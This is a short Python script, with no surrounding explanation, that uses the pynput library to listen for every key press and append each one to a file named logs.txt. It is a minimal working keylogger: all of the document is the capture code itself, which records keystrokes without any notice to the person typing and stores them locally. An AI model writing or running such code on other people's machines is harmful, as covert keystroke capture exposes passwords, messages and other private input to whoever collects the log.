from pynput.keyboard import Listener

key_information = 'logs.txt'

def write_to_file(key):
    log = str(key)
    
    with open(key_information, 'a') as f:
        f.write(log)

with Listener(on_press=write_to_file) as listener:
    listener.join()